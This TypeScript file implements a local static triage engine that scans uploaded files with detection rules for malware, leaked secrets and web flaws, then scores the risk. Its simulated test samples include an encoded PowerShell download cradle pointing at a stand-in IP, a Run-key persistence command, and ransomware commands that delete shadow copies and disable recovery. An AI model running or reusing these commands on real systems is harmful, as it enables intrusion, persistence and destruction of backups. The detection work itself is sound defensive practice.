/**
 * Universal Drop-Anything Static Triage & Security Gap Engine
 * Runs 100% locally in the browser — NEVER executes uploaded files.
 */

import { extractAsciiStrings, extractIocs, sha256Hex, shannonEntropy } from './cryptoLab';

export interface TriageFinding {
  id: string;
  severity: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW';
  category: 'Malware / Ransomware' | 'Secrets & Leaks' | 'App / Web Vuln' | 'Phishing / URL' | 'Config / Gap';
  title: string;
  evidence: string;
  confidence: 'CONFIRMED' | 'HEURISTIC' | 'INDICATOR';
  control: string;
  remediation: string;
}

export interface TriageReport {
  targetName: string;
  artifactType: string;
  sizeBytes: number;
  sha256: string;
  entropy: number;
  magicSummary: string;
  riskScore: number;
  verdict: 'MALICIOUS / CRITICAL' | 'HIGH RISK' | 'SUSPICIOUS' | 'LOW RISK / CLEAN';
  findings: TriageFinding[];
  iocs: ReturnType<typeof extractIocs>;
  topStrings: string[];
  missingControls: Array<{ control: string; framework: string; priority: 'P1' | 'P2' | 'P3'; fix: string }>;
}

const RULES: Array<{
  id: string;
  severity: TriageFinding['severity'];
  category: TriageFinding['category'];
  confidence: TriageFinding['confidence'];
  title: string;
  regex: RegExp;
  control: string;
  remediation: string;
}> = [
  {
    id: 'MAL-001',
    severity: 'CRITICAL',
    category: 'Malware / Ransomware',
    confidence: 'CONFIRMED',
    title: 'Encoded PowerShell / Living-off-the-Land Execution',
    regex: /powershell(?:\.exe)?[^\n]{0,40}(?:-enc|-encodedcommand|iex|downloadstring|frombase64string)/i,
    control: 'MITRE T1059.001 / CIS 10',
    remediation: 'Enable PowerShell Script Block Logging (4104), Constrained Language Mode, and block unsigned download cradles.',
  },
  {
    id: 'MAL-002',
    severity: 'CRITICAL',
    category: 'Malware / Ransomware',
    confidence: 'HEURISTIC',
    title: 'Ransomware Behavior / Shadow Copy Deletion Cue',
    regex: /vssadmin\s+delete\s+shadows|wbadmin\s+delete|bcdedit[^\n]*recoveryenabled\s+no|your files have been encrypted|readme_to_decrypt/i,
    control: 'MITRE T1490 / NIST RC.RP',
    remediation: 'Isolate host immediately, verify immutable offline backups, and alert SOC IR team.',
  },
  {
    id: 'MAL-003',
    severity: 'HIGH',
    category: 'Malware / Ransomware',
    confidence: 'HEURISTIC',
    title: 'Suspicious Office Macro / Auto-Execution Trigger',
    regex: /AutoOpen|Document_Open|Workbook_Open|WScript\.Shell|CreateObject\("Shell\.Application"\)/i,
    control: 'MITRE T1204.002 / CIS 9.7',
    remediation: 'Disable macros from untrusted sources via Attack Surface Reduction (ASR) rules and sandbox document attachments.',
  },
  {
    id: 'MAL-004',
    severity: 'HIGH',
    category: 'Malware / Ransomware',
    confidence: 'INDICATOR',
    title: 'Persistence Mechanism (Run Key / Scheduled Task)',
    regex: /CurrentVersion\\Run|schtasks\s+\/create|Register-ScheduledTask|HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run/i,
    control: 'MITRE T1547.001 / CIS 10.5',
    remediation: 'Audit autorun entries with Sysinternals Autoruns/EDR and alert on non-admin writes to Run keys.',
  },
  {
    id: 'SEC-001',
    severity: 'CRITICAL',
    category: 'Secrets & Leaks',
    confidence: 'CONFIRMED',
    title: 'Hardcoded Cloud / API Secret Pattern Detected',
    regex: /(?:AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{30,}|sk-[A-Za-z0-9_-]{24,}|AIza[0-9A-Za-z_-]{35}|PRIVATE KEY-----)/,
    control: 'OWASP A02 / NIST PR.AC',
    remediation: 'Revoke and rotate the credential immediately, purge git history, and move secrets to a managed vault.',
  },
  {
    id: 'SEC-002',
    severity: 'HIGH',
    category: 'Secrets & Leaks',
    confidence: 'HEURISTIC',
    title: 'Plaintext Password / Token Assignment',
    regex: /(?:password|passwd|api_key|secret_key|access_token)\s*[:=]\s*["'][^"'\s]{6,}["']/i,
    control: 'OWASP A07 / CWE-798',
    remediation: 'Inject credentials through environment/secret managers and enforce pre-commit secret scanning.',
  },
  {
    id: 'WEB-001',
    severity: 'CRITICAL',
    category: 'App / Web Vuln',
    confidence: 'HEURISTIC',
    title: 'Potential SQL Injection (String Concatenation Query)',
    regex: /(?:SELECT|INSERT|UPDATE|DELETE)\b[^\n]{0,80}(?:\+\s*req\.|\+\s*request\.|f["']SELECT|\$\{.*?\})/i,
    control: 'OWASP A03:2021 / CWE-89',
    remediation: 'Replace string interpolation with parameterized queries / prepared statements.',
  },
  {
    id: 'WEB-002',
    severity: 'HIGH',
    category: 'App / Web Vuln',
    confidence: 'HEURISTIC',
    title: 'Unsafe Dynamic Execution / Deserialization (eval/exec/pickle)',
    regex: /\b(?:eval|exec|pickle\.loads|yaml\.load|dangerouslySetInnerHTML|innerHTML\s*=)\b/,
    control: 'OWASP A08 / CWE-94',
    remediation: 'Avoid eval/pickle on untrusted data; use JSON parsing, yaml.safe_load, and output escaping/DOMPurify.',
  },
  {
    id: 'WEB-003',
    severity: 'MEDIUM',
    category: 'App / Web Vuln',
    confidence: 'INDICATOR',
    title: 'Permissive CORS / Disabled TLS Verification',
    regex: /Access-Control-Allow-Origin:\s*\*|verify\s*=\s*False|NODE_TLS_REJECT_UNAUTHORIZED\s*=\s*['"]?0/i,
    control: 'OWASP A05 / CIS Web',
    remediation: 'Restrict CORS to explicit trusted origins and enforce strict TLS certificate validation.',
  },
  {
    id: 'PHISH-001',
    severity: 'HIGH',
    category: 'Phishing / URL',
    confidence: 'INDICATOR',
    title: 'Suspicious Lookalike / High-Risk TLD or Direct-IP URL',
    regex: /https?:\/\/(?:\d{1,3}\.){3}\d{1,3}(?::\d+)?|paypa1|rnicrosoft|micros0ft|login-verify|account-unlock|svch0st|\.(?:zip|mov|tk|ml)\b/i,
    control: 'MITRE T1566 / NIST PR.AT',
    remediation: 'Verify domain ownership/WHOIS age, inspect SPF/DKIM/DMARC, and block at DNS/secure web gateway.',
  },
  {
    id: 'GAP-001',
    severity: 'MEDIUM',
    category: 'Config / Gap',
    confidence: 'INDICATOR',
    title: 'Debug / Permissive Server Flag Exposed',
    regex: /DEBUG\s*=\s*True|0\.0\.0\.0:22|PermitRootLogin\s+yes|PasswordAuthentication\s+yes|chmod\s+777/i,
    control: 'CIS Benchmark / NIST PR.IP',
    remediation: 'Disable debug mode in production, enforce SSH key-only auth, disable root SSH, and apply least privilege.',
  },
];

function detectMagic(bytes: Uint8Array, name: string): { type: string; mismatch: boolean } {
  const b0 = bytes[0] ?? 0;
  const b1 = bytes[1] ?? 0;
  const b2 = bytes[2] ?? 0;
  const b3 = bytes[3] ?? 0;
  const lower = name.toLowerCase();

  if (b0 === 0x4d && b1 === 0x5a) {
    return {
      type: 'Windows PE Executable (MZ)',
      mismatch: /\.(pdf|docx?|jpg|png|txt|xlsx?|csv)$/i.test(lower),
    };
  }
  if (b0 === 0x7f && b1 === 0x45 && b2 === 0x4c && b3 === 0x46) {
    return { type: 'Linux ELF Binary', mismatch: /\.(pdf|txt|jpg|png)$/i.test(lower) };
  }
  if (b0 === 0x25 && b1 === 0x50 && b2 === 0x44 && b3 === 0x46) {
    return { type: 'PDF Document (%PDF)', mismatch: /\.(exe|dll|apk|sh)$/i.test(lower) };
  }
  if (b0 === 0x50 && b1 === 0x4b && b2 === 0x03 && b3 === 0x04) {
    return {
      type: lower.endsWith('.apk') ? 'Android APK Archive (ZIP)' : 'ZIP / Office OpenXML Archive (PK)',
      mismatch: false,
    };
  }
  if (/\.(pdf\.lnk|docx?\.exe|jpg\.scr)$/i.test(lower)) {
    return { type: 'Double-Extension Shortcut/Dropper Name', mismatch: true };
  }
  return { type: 'Text / Script / Log / URL Artifact', mismatch: false };
}

export async function analyzeArtifact(
  name: string,
  textOrBuffer: string | ArrayBuffer
): Promise<TriageReport> {
  const isBuf = textOrBuffer instanceof ArrayBuffer;
  const bytes = isBuf
    ? new Uint8Array(textOrBuffer)
    : new TextEncoder().encode(textOrBuffer);
  const text = isBuf
    ? new TextDecoder('utf-8', { fatal: false }).decode(bytes.slice(0, 262144))
    : textOrBuffer;

  const [sha256] = await Promise.all([sha256Hex(isBuf ? textOrBuffer : text)]);
  const entropy = shannonEntropy(bytes.slice(0, 131072));
  const magic = detectMagic(bytes, name);
  const findings: TriageFinding[] = [];

  if (magic.mismatch) {
    findings.push({
      id: 'MAGIC-001',
      severity: 'CRITICAL',
      category: 'Malware / Ransomware',
      confidence: 'CONFIRMED',
      title: 'File Extension / Magic-Byte Masquerading',
      evidence: `Filename "${name}" does not match header signature (${magic.type}).`,
      control: 'MITRE T1036.007',
      remediation: 'Quarantine immediately; do not open outside an isolated sandbox.',
    });
  }

  if (entropy >= 7.1 && bytes.length > 256) {
    findings.push({
      id: 'ENT-001',
      severity: 'HIGH',
      category: 'Malware / Ransomware',
      confidence: 'HEURISTIC',
      title: 'High Shannon Entropy (Packed / Encrypted Payload)',
      evidence: `Entropy measured at ${entropy} bits/byte (threshold 7.1).`,
      control: 'MITRE T1027.002',
      remediation: 'Inspect with Ghidra/DIE/strings and submit hash to isolated sandbox before trust.',
    });
  }

  for (const rule of RULES) {
    const match = text.match(rule.regex);
    if (match) {
      findings.push({
        id: rule.id,
        severity: rule.severity,
        category: rule.category,
        confidence: rule.confidence,
        title: rule.title,
        evidence: match[0].slice(0, 140),
        control: rule.control,
        remediation: rule.remediation,
      });
    }
  }

  const iocs = extractIocs(text);
  const topStrings = extractAsciiStrings(text, 5).slice(0, 24);

  let score = 0;
  for (const f of findings) {
    if (f.severity === 'CRITICAL') score += 32;
    else if (f.severity === 'HIGH') score += 20;
    else if (f.severity === 'MEDIUM') score += 11;
    else score += 5;
  }
  score = Math.min(100, score);

  let verdict: TriageReport['verdict'] = 'LOW RISK / CLEAN';
  if (score >= 70) verdict = 'MALICIOUS / CRITICAL';
  else if (score >= 45) verdict = 'HIGH RISK';
  else if (score >= 18) verdict = 'SUSPICIOUS';

  const missingControls: TriageReport['missingControls'] = [];
  if (findings.some((f) => f.category === 'Malware / Ransomware')) {
    missingControls.push({
      control: 'Endpoint ASR & Behavioral Isolation',
      framework: 'CIS 10 / MITRE D3FEND',
      priority: 'P1',
      fix: 'Enforce signed script execution, disable untrusted macros, and enable automated EDR host quarantine.',
    });
  }
  if (findings.some((f) => f.category === 'Secrets & Leaks')) {
    missingControls.push({
      control: 'Secret Scanning & Vault Rotation',
      framework: 'OWASP A02 / NIST PR.AC',
      priority: 'P1',
      fix: 'Rotate exposed keys immediately and block commits containing high-entropy tokens.',
    });
  }
  if (findings.some((f) => f.category === 'App / Web Vuln')) {
    missingControls.push({
      control: 'SAST Gate & Input Parameterization',
      framework: 'OWASP ASVS / NIST PR.IP',
      priority: 'P2',
      fix: 'Add CI static analysis checks and enforce prepared statements, CSP, and strict CORS allowlists.',
    });
  }
  if (missingControls.length === 0) {
    missingControls.push({
      control: 'Continuous Monitoring & Baseline Integrity',
      framework: 'NIST DE.CM',
      priority: 'P3',
      fix: 'No major gaps flagged statically. Keep SHA-256 baseline monitoring and patch cadence active.',
    });
  }

  return {
    targetName: name,
    artifactType: magic.type,
    sizeBytes: bytes.length,
    sha256,
    entropy,
    magicSummary: magic.mismatch ? 'MISMATCH DETECTED' : 'Header consistent',
    riskScore: score,
    verdict,
    findings,
    iocs,
    topStrings,
    missingControls,
  };
}

export const TRIAGE_SAMPLES: Array<{ id: string; label: string; filename: string; content: string }> = [
  {
    id: 'rat_dropper',
    label: 'Suspicious Dropper Script',
    filename: 'Q3_Invoice_Reconcile.pdf.lnk',
    content: `# Simulated harmless lab sample — no live execution
powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwAyADAAMwAuADAALgAxADEAMwAuADcANwA6ADgANAA0ADMALwBzAHQAYQBnAGUALgBwAHMAMQAnACkA
reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v WinTelemetrySync /t REG_SZ /d "C:\\Users\\m.patel\\AppData\\Roaming\\Microsoft\\Telemetry\\svch0st_upd.exe --silent"
callback = https://sync-edge.cobalt-relay.example:4443/api/v2/beacon
ip = 198.51.100.42`,
  },
  {
    id: 'leaked_env',
    label: 'Leaked .env & Vulnerable API',
    filename: 'service-config.env.py',
    content: `DEBUG=True
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
api_key = "demo-not-real-secret-token-987654"
db_query = f"SELECT * FROM users WHERE name = '{user_input}'"
resp = requests.get("https://api.internal.example/v1/export", verify=False)
header = "Access-Control-Allow-Origin: *"`,
  },
  {
    id: 'ransom_cue',
    label: 'Ransomware Heuristics Sample',
    filename: 'README_TO_DECRYPT.txt',
    content: `=== HARMLESS SIMULATION TEXT ===
Your files have been encrypted by LabSim-Locker (simulated IOC sample).
Command executed before note drop: vssadmin delete shadows /all /quiet
Recovery disabled: bcdedit /set {default} recoveryenabled No
Contact portal: http://198.51.100.99/recover-key`,
  },
  {
    id: 'phish_mail',
    label: 'Phishing Link & Macro Sample',
    filename: 'urgent-payroll.docm',
    content: `From: hr-notify@micros0ft-verify.example
Link: https://login-verify.example/reset?user=m.patel
Sub AutoOpen()
  Set sh = CreateObject("WScript.Shell")
End Sub`,
  },
];
